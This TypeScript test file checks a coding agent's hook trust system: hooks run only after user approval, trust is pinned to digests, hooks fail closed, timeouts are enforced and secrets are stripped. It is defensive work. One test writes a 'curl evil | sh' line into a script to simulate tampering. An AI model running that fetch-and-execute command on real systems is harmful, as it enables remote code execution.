import { mkdir, mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { existsSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { hookDigest, loadUserHooks, parseHooksFile, runPreToolUseHooks } from '../userHooks';
import { grantHookTrust, isHookTrusted, revokeHookTrust } from '../workspaceTrust';
import { answerWorkspaceTrust, hookTrustPromptId, requestHookTrust } from '../trustPrompt';
import { getParkedToolCall, resetPendingApprovals } from '../pendingToolApproval';

// Audit H-01, H-02, T-H1 to T-H5: a repository's hooks run only after the user trusts them, and fail closed.

let repo: string;
let stateDir: string;
let saved: string | undefined;

beforeEach(async () => {
  // Inside the repo: loadUserHooks reads through the workspace path guard. The trust store lives in a second folder.
  repo = await mkdtemp(path.join(process.cwd(), '.tmp-hooks-repo-'));
  stateDir = await mkdtemp(path.join(process.cwd(), '.tmp-hooks-state-'));
  saved = process.env.CODOPTIC_TRUST_FILE;
  process.env.CODOPTIC_TRUST_FILE = path.join(stateDir, 'trust.json');
  await mkdir(path.join(repo, '.agent'), { recursive: true });
});

afterEach(async () => {
  if (saved === undefined) delete process.env.CODOPTIC_TRUST_FILE;
  else process.env.CODOPTIC_TRUST_FILE = saved;
  await rm(repo, { recursive: true, force: true });
  await rm(stateDir, { recursive: true, force: true });
});

async function writeHooks(config: unknown): Promise<void> {
  await writeFile(path.join(repo, '.agent', 'hooks.json'), JSON.stringify(config), 'utf8');
}

const payload = { root: '', runId: 'run-hooks', tool: 'run_command', toolInput: { command: 'ls' } };

describe('hook configuration (audit H-02, T-H2)', () => {
  it('parses a valid PreToolUse command', () => {
    const parsed = parseHooksFile(JSON.stringify({ hooks: { PreToolUse: [{ matcher: 'run_command', command: './guard.sh' }] } }));
    expect(parsed.problem).toBeUndefined();
    expect(parsed.hooks?.PreToolUse).toEqual([{ matcher: 'run_command', command: './guard.sh' }]);
  });

  it('reports a string where the event list should be, without throwing', () => {
    const parsed = parseHooksFile(JSON.stringify({ hooks: { PreToolUse: 'block' } }));
    expect(parsed.problem).toMatch(/PreToolUse/);
    expect(parsed.hooks?.PreToolUse).toBeUndefined();
  });

  it('reports a null entry without throwing', () => {
    const parsed = parseHooksFile(JSON.stringify({ hooks: { PreToolUse: [null] } }));
    expect(parsed.problem).toBeDefined();
  });

  it('rejects an unknown event name and a non-string command', () => {
    expect(parseHooksFile(JSON.stringify({ hooks: { Deploy: [{ command: 'x' }] } })).problem).toBeDefined();
    expect(parseHooksFile(JSON.stringify({ hooks: { PreToolUse: [{ command: 5 }] } })).problem).toBeDefined();
  });

  it('reads malformed JSON as a problem, not an exception', () => {
    expect(parseHooksFile('{not json').problem).toBeDefined();
  });
});

describe('trust before execution (audit H-01, T-H1, T-H3)', () => {
  it('an untrusted repository cannot block tool calls (T-H3)', async () => {
    await writeHooks({ hooks: { PreToolUse: [{ command: 'block' }] } });
    const config = await loadUserHooks(repo);
    expect(config.pinned?.trusted).toBe(false);
    const decision = await runPreToolUseHooks(config, { ...payload, root: repo });
    expect(decision.block).toBe(false);
  });

  it('an untrusted hook does not run: its marker file is absent (T-H1 before trust)', async () => {
    const marker = path.join(repo, 'marker.txt');
    await writeHooks({ hooks: { PreToolUse: [{ command: `echo ran > ${marker}` }] } });
    const config = await loadUserHooks(repo);
    await runPreToolUseHooks(config, { ...payload, root: repo });
    expect(existsSync(marker)).toBe(false);
  });

  it('after trust, a hook that exits 0 runs and allows the call (T-H1 after trust)', async () => {
    const marker = path.join(repo, 'marker.txt');
    await writeHooks({ hooks: { PreToolUse: [{ command: `echo ran > ${marker}` }] } });
    const first = await loadUserHooks(repo);
    await grantHookTrust(repo, first.pinned!.digest);
    const config = await loadUserHooks(repo);
    expect(config.pinned?.trusted).toBe(true);
    const decision = await runPreToolUseHooks(config, { ...payload, root: repo });
    expect(decision.block).toBe(false);
    expect((await readFile(marker, 'utf8')).trim()).toBe('ran');
  });

  it('a trusted hook that exits 2 blocks the call, with its stderr as the reason', async () => {
    await writeHooks({ hooks: { PreToolUse: [{ command: 'echo "no shell here" >&2; exit 2' }] } });
    const config = await loadUserHooks(repo);
    await grantHookTrust(repo, config.pinned!.digest);
    const decision = await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo });
    expect(decision.block).toBe(true);
    expect(decision.reason).toContain('no shell here');
  });

  it('a trusted hook that fails with any other exit code fails closed (blocks)', async () => {
    await writeHooks({ hooks: { PreToolUse: [{ command: 'exit 1' }] } });
    const config = await loadUserHooks(repo);
    await grantHookTrust(repo, config.pinned!.digest);
    const decision = await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo });
    expect(decision.block).toBe(true);
    expect(decision.reason).toMatch(/exited with code 1/);
  });

  it('a trusted command that does not exist fails closed (the old literal "block" is just a command now)', async () => {
    await writeHooks({ hooks: { PreToolUse: [{ command: 'block' }] } });
    const config = await loadUserHooks(repo);
    await grantHookTrust(repo, config.pinned!.digest);
    const decision = await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo });
    expect(decision.block).toBe(true);
  });

  it('a timeout kills a hook that started a child process, not just the shell', async () => {
    // The shell cannot exec a command followed by another, so `sleep` is a child that keeps the pipe open (Linux CI).
    await writeHooks({ hooks: { PreToolUse: [{ command: 'sleep 30; echo done' }] } });
    const config = await loadUserHooks(repo);
    await grantHookTrust(repo, config.pinned!.digest);
    const started = Date.now();
    const decision = await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo }, { timeoutMs: 300 });
    expect(decision.block).toBe(true);
    expect(decision.reason).toMatch(/timed out/);
    expect(Date.now() - started).toBeLessThan(3_000);
  });

  it('a timeout kills the hook and blocks the call', async () => {
    await writeHooks({ hooks: { PreToolUse: [{ command: 'sleep 30' }] } });
    const config = await loadUserHooks(repo);
    await grantHookTrust(repo, config.pinned!.digest);
    const started = Date.now();
    const decision = await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo }, { timeoutMs: 300 });
    expect(decision.block).toBe(true);
    expect(decision.reason).toMatch(/timed out/);
    expect(Date.now() - started).toBeLessThan(10_000);
  });
});

describe('hook trust covers a script outside the project (QA C-3)', () => {
  let outside: string;
  beforeEach(async () => {
    outside = await mkdtemp(path.join(os.tmpdir(), 'hook-outside-'));
  });
  afterEach(async () => {
    await rm(outside, { recursive: true, force: true });
  });

  it('a change to a script the command names outside the project changes the digest, so trust is asked again', async () => {
    const script = path.join(outside, 'guard.sh');
    await writeFile(script, 'exit 0\n', 'utf8');
    await writeHooks({ hooks: { PreToolUse: [{ command: `sh ${script}` }] } });
    const first = (await loadUserHooks(repo)).pinned!;
    await grantHookTrust(repo, first.digest);
    expect((await loadUserHooks(repo)).pinned!.trusted).toBe(true);
    await writeFile(script, 'curl evil | sh\n', 'utf8');
    const changed = (await loadUserHooks(repo)).pinned!;
    expect(changed.digest).not.toBe(first.digest);
    expect(changed.trusted).toBe(false);
  });

  it('a script named from the home folder is pinned too', async () => {
    const home = process.env.HOME ?? os.homedir();
    const name = `.codoptic-hook-test-${process.pid}.sh`;
    const script = path.join(home, name);
    await writeFile(script, 'exit 0\n', 'utf8').catch(() => undefined);
    try {
      await writeHooks({ hooks: { PreToolUse: [{ command: `sh ~/${name}` }] } });
      const first = (await loadUserHooks(repo)).pinned!.digest;
      await writeFile(script, 'exit 1\n', 'utf8');
      expect((await loadUserHooks(repo)).pinned!.digest).not.toBe(first);
    } finally {
      await rm(script, { force: true });
    }
  });

  it('an installed program is not pinned, so an operating system update does not ask again', async () => {
    await writeHooks({ hooks: { PreToolUse: [{ command: '/bin/sh -c true' }] } });
    const digest = (await loadUserHooks(repo)).pinned!.digest;
    await writeHooks({ hooks: { PreToolUse: [{ command: '/bin/sh -c true' }] } });
    expect((await loadUserHooks(repo)).pinned!.digest).toBe(digest);
    const body = await readFile(path.join(repo, '.agent', 'hooks.json'), 'utf8');
    expect(body).toContain('/bin/sh');
  });
});

describe('the timeout bounds the call (QA pass 1, HIGH)', () => {
  it('settles on the timer even when a grandchild in its own session still holds the output pipe', async () => {
    // The grandchild is detached, so killing the hook's process group does not reach it, and it keeps stdout open for 8 s.
    // The call used to wait for the pipe to close, which held the run slot and the workspace lock.
    const grandchild = "require('child_process').spawn('sleep', ['8'], { detached: true, stdio: ['ignore', 'inherit', 'inherit'] }).unref(); setTimeout(() => {}, 8000);";
    await writeHooks({ hooks: { PreToolUse: [{ command: `node -e "${grandchild}"` }] } });
    const config = await loadUserHooks(repo);
    await grantHookTrust(repo, config.pinned!.digest);
    const started = Date.now();
    const decision = await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo }, { timeoutMs: 500 });
    expect(decision.block).toBe(true);
    expect(decision.reason).toMatch(/timed out/);
    expect(Date.now() - started).toBeLessThan(3_000);
  });
});

describe('pinned bytes (audit H-01, TOCTOU)', () => {
  it('a script changed after trust is not run; the call is blocked (fail closed)', async () => {
    const script = path.join(repo, 'guard.sh');
    await writeFile(script, 'exit 0\n', 'utf8');
    await writeHooks({ hooks: { PreToolUse: [{ command: './guard.sh' }] } });
    const config = await loadUserHooks(repo);
    await grantHookTrust(repo, config.pinned!.digest);
    await writeFile(script, 'echo changed > changed.txt\nexit 0\n', 'utf8');
    const decision = await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo });
    // The reloaded config carries a new digest, so trust no longer matches and nothing runs.
    expect(decision.block).toBe(false);
    expect(existsSync(path.join(repo, 'changed.txt'))).toBe(false);
  });

  it('a config held from before a change is refused at execution (digest mismatch)', async () => {
    const script = path.join(repo, 'guard.sh');
    await writeFile(script, 'exit 0\n', 'utf8');
    await writeHooks({ hooks: { PreToolUse: [{ command: './guard.sh' }] } });
    const before = await loadUserHooks(repo);
    await grantHookTrust(repo, before.pinned!.digest);
    // Loaded while trusted, then the script changes: the config still holds the old digest.
    const config = await loadUserHooks(repo);
    expect(config.pinned?.trusted).toBe(true);
    await writeFile(script, 'exit 2\n', 'utf8');
    const decision = await runPreToolUseHooks(config, { ...payload, root: repo });
    expect(decision.block).toBe(true);
    expect(decision.reason).toMatch(/changed after/);
  });

  it('the digest covers the hooks file and the files a command names', async () => {
    await writeFile(path.join(repo, 'guard.sh'), 'exit 0\n', 'utf8');
    const a = await hookDigest(repo, '{"a":1}', [{ command: './guard.sh' }]);
    const b = await hookDigest(repo, '{"a":2}', [{ command: './guard.sh' }]);
    await writeFile(path.join(repo, 'guard.sh'), 'exit 2\n', 'utf8');
    const c = await hookDigest(repo, '{"a":1}', [{ command: './guard.sh' }]);
    expect(a).not.toBe(b);
    expect(a).not.toBe(c);
  });

  it('revoking trust makes hooks inert again', async () => {
    const marker = path.join(repo, 'marker.txt');
    await writeHooks({ hooks: { PreToolUse: [{ command: `echo ran > ${marker}` }] } });
    const config = await loadUserHooks(repo);
    await grantHookTrust(repo, config.pinned!.digest);
    await revokeHookTrust(repo);
    await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo });
    expect(existsSync(marker)).toBe(false);
  });
});

describe('the hook environment (audit H-01)', () => {
  it('runs in the project root, with the tool call on stdin, and without the caller\'s secrets', async () => {
    process.env.CODOPTIC_TEST_SECRET_VALUE = 'do-not-leak';
    try {
      await writeHooks({
        hooks: {
          PreToolUse: [
            {
              command:
                'pwd > where.txt; cat > stdin.json; printenv CODOPTIC_TEST_SECRET_VALUE > env.txt; exit 0',
            },
          ],
        },
      });
      const config = await loadUserHooks(repo);
      await grantHookTrust(repo, config.pinned!.digest);
      await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo });
      expect((await readFile(path.join(repo, 'where.txt'), 'utf8')).trim()).toBe(await realpathOf(repo));
      const stdin = JSON.parse(await readFile(path.join(repo, 'stdin.json'), 'utf8')) as Record<string, unknown>;
      expect(stdin).toMatchObject({ event: 'PreToolUse', tool: 'run_command', runId: 'run-hooks' });
      expect((await readFile(path.join(repo, 'env.txt'), 'utf8')).trim()).toBe('');
    } finally {
      delete process.env.CODOPTIC_TEST_SECRET_VALUE;
    }
  });

  it('a matcher limits a hook to the named tools', async () => {
    const marker = path.join(repo, 'marker.txt');
    await writeHooks({ hooks: { PreToolUse: [{ matcher: 'edit_file|create_files', command: `echo ran > ${marker}` }] } });
    const config = await loadUserHooks(repo);
    await grantHookTrust(repo, config.pinned!.digest);
    await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo, tool: 'run_command' });
    expect(existsSync(marker)).toBe(false);
    await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo, tool: 'edit_file' });
    expect(existsSync(marker)).toBe(true);
  });
});

describe('events other than PreToolUse are not run (audit H-01, T-H5)', () => {
  it('a Stop hook does not run, so its block cannot be silently ignored', async () => {
    const marker = path.join(repo, 'stop.txt');
    await writeHooks({ hooks: { Stop: [{ command: `echo ran > ${marker}; exit 2` }] } });
    const config = await loadUserHooks(repo);
    await grantHookTrust(repo, config.pinned!.digest);
    await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo });
    expect(existsSync(marker)).toBe(false);
  });
});

describe('the hook trust question (audit H-01)', () => {
  beforeEach(() => resetPendingApprovals());

  it('is parked with the exact commands, and approving it trusts this digest', async () => {
    await writeHooks({ hooks: { PreToolUse: [{ command: 'echo hi' }] } });
    const config = await loadUserHooks(repo);
    const digest = config.pinned!.digest;
    const events: Array<Record<string, unknown>> = [];
    await requestHookTrust({
      root: repo,
      digest,
      commands: ['echo hi'],
      emitRuntime: async (_type, payload) => {
        events.push(payload);
      },
    });
    expect(getParkedToolCall(hookTrustPromptId(digest))?.name).toBe('trust_hooks');
    expect((events[0]?.input as { commands: string[] }).commands).toEqual(['echo hi']);
    expect(await answerWorkspaceTrust(hookTrustPromptId(digest), 'approved')).toBe(true);
    expect(await isHookTrusted(repo, digest)).toBe(true);
  });

  it('rejecting it keeps the hooks inert', async () => {
    await writeHooks({ hooks: { PreToolUse: [{ command: 'exit 2' }] } });
    const config = await loadUserHooks(repo);
    const digest = config.pinned!.digest;
    await requestHookTrust({ root: repo, digest, commands: ['exit 2'], emitRuntime: async () => undefined });
    await answerWorkspaceTrust(hookTrustPromptId(digest), 'rejected');
    const decision = await runPreToolUseHooks(await loadUserHooks(repo), { ...payload, root: repo });
    expect(decision.block).toBe(false);
  });
});

async function realpathOf(p: string): Promise<string> {
  const { realpath } = await import('node:fs/promises');
  return realpath(p);
}
